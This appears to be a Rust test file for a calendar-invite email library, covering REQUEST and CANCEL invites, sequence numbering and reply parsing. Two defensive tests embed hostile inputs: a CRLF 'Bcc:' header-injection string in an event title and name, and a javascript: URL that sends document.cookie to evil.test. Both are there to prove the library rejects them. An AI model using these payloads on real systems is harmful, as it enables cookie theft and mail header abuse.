//! Invites by email: a REQUEST to the attendees with the method in its MIME part, updates with a
//! higher SEQUENCE from any server, cancellations, replies, and the assertions apps test with.

mod common;

use common::{Guest, cluster, golden};
use laravel::mail::{self, Message};
use laravel::time::{Timestamp, ToSpan};
use laravel_calendar::{Error, Event, Invite, InviteAssertions, Method, Reply, Rsvp};

fn launch() -> Event {
    let starts: Timestamp = "2026-12-11T15:00:00Z".parse().unwrap();
    Event::create("Launch")
        .uid("launch-2026@acme.test")
        .starts_at(starts)
        .ends_at(starts + 90.minutes())
        .location("Main hall")
        .attendee(("ann@example.com", "Ann Lee"))
        .attendee("bo@example.com")
}

#[laravel::test]
async fn an_invite_goes_to_the_attendees_as_a_request_in_its_own_mime_part() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let fake = mail::fake();
            let invite = Invite::request(&launch()).await.unwrap();
            assert_eq!((invite.method(), invite.sequence()), (Method::Request, 0));
            golden("invite-request", invite.ics());

            mail::queue(invite.clone()).await.unwrap();
            fake.assert_invited("ann@example.com", |invite| invite.summary() == "Launch")
                .assert_invited("bo@example.com", |invite| {
                    invite.uid() == "launch-2026@acme.test"
                })
                .assert_not_cancelled("ann@example.com");

            let email = mail::render(invite).unwrap();
            assert!(email.has_to("ann@example.com") && email.has_to("bo@example.com"));
            assert_eq!(
                email.subject(),
                "Invitation: Launch @ Fri Dec 11, 2026 15:00 (UTC)"
            );
            let [attachment] = email.attachments() else {
                panic!("one attachment")
            };
            assert_eq!(attachment.file_name(), "invite.ics");
            assert_eq!(
                attachment.mime_type(),
                "text/calendar; charset=utf-8; method=REQUEST"
            );
            let html = email.html().unwrap();
            assert!(
                html.contains("Launch")
                    && html.contains("Friday, December 11, 2026 15:00 – 16:30 (UTC)"),
                "{html}"
            );
            assert!(html.contains("Acme Events invited you"), "{html}");
            assert!(email.text().unwrap().contains("Main hall"));

            // What SES and SMTP send: the calendar part keeps its method for Gmail and Outlook.
            let mime = String::from_utf8(email.to_mime().await.unwrap()).unwrap();
            assert!(
                mime.contains("Content-Type: text/calendar; charset=utf-8; method=REQUEST"),
                "{mime}"
            );
            assert!(mime.contains("filename=\"invite.ics\""), "{mime}");

            let calendar = invite_calendar(&fake);
            assert_eq!(calendar.get("METHOD"), Some("REQUEST"));
            let event = calendar.events()[0];
            assert_eq!(event.get("SEQUENCE"), Some("0"));
            assert_eq!(
                event.get("DTSTAMP"),
                Some("20261211T120000Z"),
                "when it was sent"
            );
            let organizer = event.all("ORGANIZER").next().unwrap();
            assert_eq!(
                (organizer.param("CN"), organizer.value.as_str()),
                (Some("Acme Events"), "mailto:events@acme.test"),
                "the application's mail sender, when the event names no organizer"
            );
            let rsvp: Vec<_> = event.all("ATTENDEE").map(|a| a.param("RSVP")).collect();
            assert_eq!(rsvp, [Some("TRUE"), Some("TRUE")]);
        })
        .await;
}

fn invite_calendar(fake: &laravel::mail::MailFake) -> laravel_calendar::Component {
    fake.queued::<Invite>()[0].mailable().calendar()
}

#[laravel::test]
async fn each_change_gets_a_higher_sequence_and_the_same_invite_again_doesnt() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let sent = async |event: &Event, cancel: bool| {
                let invite = if cancel {
                    Invite::cancel(event).await
                } else {
                    Invite::request(event).await
                };
                let invite = invite.unwrap();
                (
                    invite.sequence(),
                    mail::render(invite).unwrap().subject().to_owned(),
                )
            };
            let event = launch();
            assert_eq!(sent(&event, false).await.0, 0);
            assert_eq!(sent(&event, false).await.0, 0, "nothing changed");
            assert_eq!(
                sent(&event.clone().attendee("cy@example.com"), false)
                    .await
                    .0,
                0,
                "a new attendee isn't a change"
            );

            let moved = event.clone().location("Room 4");
            assert_eq!(
                sent(&moved, false).await,
                (
                    1,
                    "Updated invitation: Launch @ Fri Dec 11, 2026 15:00 (UTC)".to_owned()
                )
            );
            let later = moved
                .clone()
                .ends_at("2026-12-11T17:00:00Z".parse::<Timestamp>().unwrap());
            assert_eq!(sent(&later, false).await.0, 2);
            assert_eq!(
                sent(&later, true).await,
                (
                    3,
                    "Cancelled: Launch @ Fri Dec 11, 2026 15:00 (UTC)".to_owned()
                )
            );
            assert_eq!(sent(&later, true).await.0, 3, "the same cancellation again");
            assert_eq!(
                sent(&later, false).await.0,
                4,
                "back on: newer than the cancellation"
            );
        })
        .await;
}

#[laravel::test]
async fn a_cancellation_matches_its_golden_file() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            Invite::request(&launch()).await.unwrap();
            let cancel = Invite::cancel(&launch()).await.unwrap();
            assert_eq!((cancel.method(), cancel.sequence()), (Method::Cancel, 1));
            golden("invite-cancel", cancel.ics());
            let calendar = cancel.calendar();
            assert_eq!(calendar.get("METHOD"), Some("CANCEL"));
            assert_eq!(calendar.events()[0].get("STATUS"), Some("CANCELLED"));
            let email = mail::render(cancel).unwrap();
            assert_eq!(
                email.attachments()[0].mime_type(),
                "text/calendar; charset=utf-8; method=CANCEL"
            );
            assert!(email.html().unwrap().contains("Cancelled: Launch"));
        })
        .await;
}

#[laravel::test]
async fn servers_sending_at_once_never_give_two_changes_one_sequence() {
    let cluster = cluster(4).await;
    cluster
        .on(0, async || Invite::request(&launch()).await.unwrap())
        .await;

    // Eight different versions from four servers at once: each gets its own number.
    let runs: Vec<_> = (0..8)
        .map(|i| {
            let app = cluster.apps[i % cluster.apps.len()].clone();
            tokio::spawn(async move {
                app.scope(async move || {
                    let event = launch().location(format!("Room {i}"));
                    Invite::request(&event).await.unwrap().sequence()
                })
                .await
            })
        })
        .collect();
    let mut sequences = Vec::new();
    for run in runs {
        sequences.push(run.await.expect("an invite panicked"));
    }
    sequences.sort_unstable();
    assert_eq!(sequences, (1..=8).collect::<Vec<_>>());

    // The same version from four servers at once: one number.
    let runs: Vec<_> = (0..4)
        .map(|i| {
            let app = cluster.apps[i].clone();
            tokio::spawn(async move {
                app.scope(async || {
                    Invite::request(&launch().location("Atrium"))
                        .await
                        .unwrap()
                        .sequence()
                })
                .await
            })
        })
        .collect();
    let mut same = Vec::new();
    for run in runs {
        same.push(run.await.expect("an invite panicked"));
    }
    assert_eq!(same, [9, 9, 9, 9]);
}

#[laravel::test]
async fn an_invite_needs_a_uid_and_someone_to_go_to() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let starts: Timestamp = "2026-12-11T15:00:00Z".parse().unwrap();
            let no_uid = Event::create("Launch")
                .starts_at(starts)
                .attendee("ann@example.com");
            let error = Invite::request(&no_uid).await.unwrap_err();
            assert!(
                matches!(error.downcast_ref::<Error>(), Some(Error::NoUid { .. })),
                "{error}"
            );
            assert!(error.to_string().contains(".uid("), "{error}");

            let unreadable = launch().repeat(laravel_calendar::Repeat::monthly().on_day(40));
            let error = Invite::request(&unreadable).await.unwrap_err();
            assert!(
                matches!(error.downcast_ref::<Error>(), Some(Error::BadRepeat { .. })),
                "{error}"
            );

            let nobody = Event::create("Launch")
                .uid("launch@acme.test")
                .starts_at(starts);
            let error = Invite::cancel(&nobody).await.unwrap_err();
            assert!(
                matches!(
                    error.downcast_ref::<Error>(),
                    Some(Error::NoAttendees { .. })
                ),
                "{error}"
            );
        })
        .await;
}

#[laravel::test]
async fn the_assertions_say_what_was_sent_when_they_fail() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let fake = mail::fake();
            mail::send(Invite::request(&launch()).await.unwrap()).await.unwrap();
            fake.assert_invited("ann@example.com", |invite| invite.sequence() == 0)
                .assert_not_invited("cy@example.com")
                .assert_not_cancelled("bo@example.com");

            let failed = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                fake.assert_cancelled("ann@example.com", |_| true);
            }))
            .unwrap_err();
            let message = failed.downcast_ref::<String>().unwrap();
            assert!(
                message.contains("No CANCEL to ann@example.com")
                    && message.contains("REQUEST `Launch` (launch-2026@acme.test, SEQUENCE 0) to ann@example.com, bo@example.com"),
                "{message}"
            );
            let failed = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
                fake.assert_not_invited("bo@example.com");
            }));
            assert!(failed.is_err());
        })
        .await;
}

#[laravel::test]
async fn the_assertions_see_an_invite_attached_to_an_email_of_your_own() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let fake = mail::fake();
            let invite = Invite::request(&launch()).await.unwrap();
            mail::to("ann@example.com")
                .send(
                    Message::new()
                        .subject("Your tickets")
                        .attach(invite.attachment()),
                )
                .await
                .unwrap();
            let cancel = Invite::cancel(&launch()).await.unwrap();
            mail::to("bo@example.com")
                .queue(
                    Message::new()
                        .subject("Your refund")
                        .attach(cancel.attachment()),
                )
                .await
                .unwrap();

            fake.assert_invited("ann@example.com", |invite| {
                (invite.summary(), invite.uid(), invite.sequence())
                    == ("Launch", "launch-2026@acme.test", 0)
                    && invite.calendar().events()[0].get("LOCATION") == Some("Main hall")
            })
            .assert_cancelled("bo@example.com", |invite| invite.sequence() == 1)
            .assert_not_invited("bo@example.com")
            .assert_not_cancelled("ann@example.com");
        })
        .await;
}

/// Where the assertion that `assert` makes panics.
fn panics_at(assert: impl FnOnce()) -> String {
    let at = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
    let (seen, this) = (at.clone(), std::thread::current().id());
    let before = std::panic::take_hook();
    std::panic::set_hook(Box::new(move |info| {
        if std::thread::current().id() == this {
            *seen.lock().unwrap() = info.location().unwrap().to_string();
        }
    }));
    let failed = std::panic::catch_unwind(std::panic::AssertUnwindSafe(assert)).is_err();
    std::panic::set_hook(before);
    assert!(failed, "the assertion passed");
    at.lock().unwrap().clone()
}

#[laravel::test]
async fn a_failed_assertion_points_at_the_test() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let fake = mail::fake();
            mail::send(Invite::request(&launch()).await.unwrap())
                .await
                .unwrap();
            let places = [
                panics_at(|| {
                    fake.assert_invited("cy@example.com", |_| true);
                }),
                panics_at(|| {
                    fake.assert_cancelled("ann@example.com", |_| true);
                }),
                panics_at(|| {
                    fake.assert_not_invited("ann@example.com");
                }),
                panics_at(|| {
                    mail::fake()
                        .assert_not_cancelled("ann@example.com")
                        .assert_invited("ann@example.com", |_| false);
                }),
            ];
            for at in places {
                assert!(at.starts_with(&format!("{}:", file!())), "{at}");
            }
        })
        .await;
}

#[laravel::test]
async fn an_answer_is_a_column_as_it_is() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let reply = Reply::parse(
                "BEGIN:VCALENDAR\r\nMETHOD:REPLY\r\nBEGIN:VEVENT\r\nUID:launch-2026@acme.test\r\n\
                 ATTENDEE;PARTSTAT=TENTATIVE:mailto:ann@example.com\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n",
            )
            .unwrap();
            let guest = Guest::create()
                .email(&reply.attendee)
                .rsvp(reply.rsvp)
                .await
                .unwrap();
            let maybe = Guest::query()
                .filter(Guest::rsvp.eq(Rsvp::Tentative))
                .first_or_fail()
                .await
                .unwrap();
            assert_eq!((maybe.id, maybe.rsvp), (guest.id, Rsvp::Tentative));
            let stored: Vec<String> = laravel::db::table("guests").pluck("rsvp").await.unwrap();
            assert_eq!(stored, ["tentative"], "as JSON and forms have it");
            let unanswered = Guest::create().email("bo@example.com").await.unwrap();
            assert_eq!(unanswered.rsvp, Rsvp::NeedsAction);
        })
        .await;
}

#[test]
fn replies_from_gmail_and_outlook_read_as_an_answer() {
    let fixture = |name: &str| {
        std::fs::read_to_string(format!(
            "{}/tests/fixtures/{name}",
            env!("CARGO_MANIFEST_DIR")
        ))
        .unwrap()
    };
    let gmail = Reply::parse(&fixture("gmail-reply.ics")).unwrap();
    assert_eq!(
        (
            gmail.uid.as_str(),
            gmail.attendee.as_str(),
            gmail.rsvp,
            gmail.sequence
        ),
        (
            "launch-2026@acme.test",
            "ann@example.com",
            Rsvp::Accepted,
            1
        )
    );
    let outlook = Reply::parse(&fixture("outlook-reply.ics")).unwrap();
    assert_eq!(
        (
            outlook.uid.as_str(),
            outlook.attendee.as_str(),
            outlook.rsvp,
            outlook.sequence
        ),
        (
            "launch-2026@acme.test",
            "bo@example.com",
            Rsvp::Tentative,
            1
        )
    );

    for (text, says) in [
        (
            "BEGIN:VCALENDAR\r\nMETHOD:REQUEST\r\nEND:VCALENDAR\r\n",
            "METHOD isn't REPLY",
        ),
        (
            "BEGIN:VCALENDAR\r\nMETHOD:REPLY\r\nEND:VCALENDAR\r\n",
            "no event",
        ),
        (
            "BEGIN:VCALENDAR\r\nMETHOD:REPLY\r\nBEGIN:VEVENT\r\nUID:x\r\nATTENDEE:mailto:a@b.c\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n",
            "PARTSTAT",
        ),
        ("not a calendar", "isn't iCalendar"),
    ] {
        let error = Reply::parse(text).unwrap_err().to_string();
        assert!(error.contains(says), "{text:?}: {error}");
    }
}

#[laravel::test]
async fn a_line_break_in_a_title_or_a_name_doesnt_stop_the_invite() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let starts: Timestamp = "2026-12-11T15:00:00Z".parse().unwrap();
            let event = Event::create("Launch\r\nBcc: evil@example.com")
                .uid("launch-2026@acme.test")
                .starts_at(starts)
                .attendee(("ann@example.com", "Ann\r\nBcc: evil@example.com"))
                .attendee("bo@example.com");
            let email = mail::render(Invite::request(&event).await.unwrap()).unwrap();
            assert_eq!(
                email.subject(),
                "Invitation: Launch Bcc: evil@example.com @ Fri Dec 11, 2026 15:00 (UTC)"
            );
            assert!(email.has_to("ann@example.com") && email.has_to("bo@example.com"));
            let mime = String::from_utf8(email.to_mime().await.unwrap()).unwrap();
            let (headers, _) = mime.split_once("\r\n\r\n").unwrap();
            assert!(
                !headers.to_ascii_lowercase().contains("\nbcc:"),
                "{headers}"
            );

            let custom = Invite::request(&event)
                .await
                .unwrap()
                .subject("You're in\nBcc: x");
            assert_eq!(mail::render(custom).unwrap().subject(), "You're in Bcc: x");
        })
        .await;
}

#[laravel::test]
async fn the_invite_links_only_to_a_web_page() {
    let cluster = cluster(1).await;
    cluster
        .on(0, async || {
            let event = launch().url("javascript:fetch('https://evil.test/'+document.cookie)");
            let error = Invite::request(&event).await.unwrap_err();
            assert!(
                matches!(error.downcast_ref::<Error>(), Some(Error::BadUrl { .. })),
                "{error}"
            );
            let page = launch().url("https://acme.test/launch");
            let email = mail::render(Invite::request(&page).await.unwrap()).unwrap();
            assert!(email.html().unwrap().contains("https://acme.test/launch"));
        })
        .await;
}

#[test]
fn a_replys_attendee_is_lowercased_in_ascii_only() {
    // U+212A KELVIN SIGN lowercases to a plain `k` in Unicode.
    let reply = Reply::parse(
        "BEGIN:VCALENDAR\r\nMETHOD:REPLY\r\nBEGIN:VEVENT\r\nUID:x\r\nATTENDEE;PARTSTAT=ACCEPTED:mailto:\u{212A}ate@Example.com\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n",
    )
    .unwrap();
    assert_eq!(reply.attendee, "\u{212A}ate@example.com");
}
